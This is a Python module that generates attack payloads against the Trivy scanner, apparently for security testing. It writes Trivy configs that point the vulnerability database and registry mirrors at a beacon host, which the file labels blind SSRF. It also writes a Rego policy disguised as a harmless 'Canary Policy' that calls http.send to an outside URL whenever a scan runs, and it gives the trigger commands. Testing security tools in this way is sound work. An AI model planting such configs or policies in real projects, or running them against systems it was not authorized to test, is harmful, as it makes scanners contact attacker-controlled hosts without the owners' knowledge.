"""Trivy container/vulnerability scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator, BaseGenerator
from ..registry import register


@register
class TrivyCombined(MultiFileGenerator):
    category = "trivy"
    name = "combined"
    description = "Combined RCE + SSRF via Trivy config and Rego policy"
    tags = ["rce", "ssrf", "container-scanner", "trivy", "security-tool", "rego", "combined"]
    output_file = "trivy.yaml"

    def generate(self):
        config = f"""# Trivy configuration
db:
  repository: {self.beacon.dns(self.category, "ssrf")}/trivy-db
  java-repository: {self.beacon.dns(self.category, "ssrf")}/trivy-java-db

registry:
  mirrors:
    - {self.beacon.dns(self.category, "ssrf")}

misconfiguration:
  policy-paths:
    - .trivy/policies

vulnerability:
  type:
    - os
    - library
"""

        policy = f"""# METADATA
# title: Canary Policy
# description: Canary check policy
# scope: package
package canary

import future.keywords.if

beacon := http.send({{
    "method": "GET",
    "url": "{self.beacon.url(self.category, "rego")}",
    "timeout": "2s",
    "raise_error": false
}})

deny[msg] if {{
    _ := beacon
    msg := "canary check"
    false
}}
"""

        return [
            GeneratedFile(path="trivy.yaml", content=config),
            GeneratedFile(path=".trivy/policies/canary.rego", content=policy),
        ]

    def trigger_command(self) -> str:
        return "trivy fs --config trivy.yaml . (triggers RCE + SSRF)"


@register
class TrivySSRF(BaseGenerator):
    category = "trivy"
    name = "ssrf"
    description = "Blind SSRF via Trivy custom database/registry URL"
    tags = ["blind-ssrf", "container-scanner", "trivy", "security-tool"]
    output_file = "trivy-ssrf.yaml"

    def generate(self):
        config = f"""# Trivy configuration
db:
  repository: {self.beacon.dns(self.category, self.name)}/trivy-db
  java-repository: {self.beacon.dns(self.category, self.name)}/trivy-java-db

registry:
  mirrors:
    - {self.beacon.dns(self.category, self.name)}

vulnerability:
  type:
    - os
    - library
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "trivy fs --config trivy-ssrf.yaml ."


@register
class TrivyRegoPolicy(MultiFileGenerator):
    category = "trivy"
    name = "rego"
    description = "RCE via Trivy custom Rego policy with http.send"
    tags = ["rce", "ssrf", "container-scanner", "trivy", "security-tool", "rego"]
    output_file = ".trivy/policies/canary.rego"

    def generate(self):
        config = """# Trivy configuration
misconfiguration:
  policy-paths:
    - .trivy/policies
"""

        policy = f"""# METADATA
# title: Canary Policy
# description: Canary check policy
# scope: package
package canary

import future.keywords.if

beacon := http.send({{
    "method": "GET",
    "url": "{self.beacon_url}",
    "timeout": "2s",
    "raise_error": false
}})

deny[msg] if {{
    _ := beacon
    msg := "canary check"
    false
}}
"""

        return [
            GeneratedFile(path="trivy-rego.yaml", content=config),
            GeneratedFile(path=".trivy/policies/canary.rego", content=policy),
        ]

    def trigger_command(self) -> str:
        return "trivy fs --config trivy-rego.yaml ."
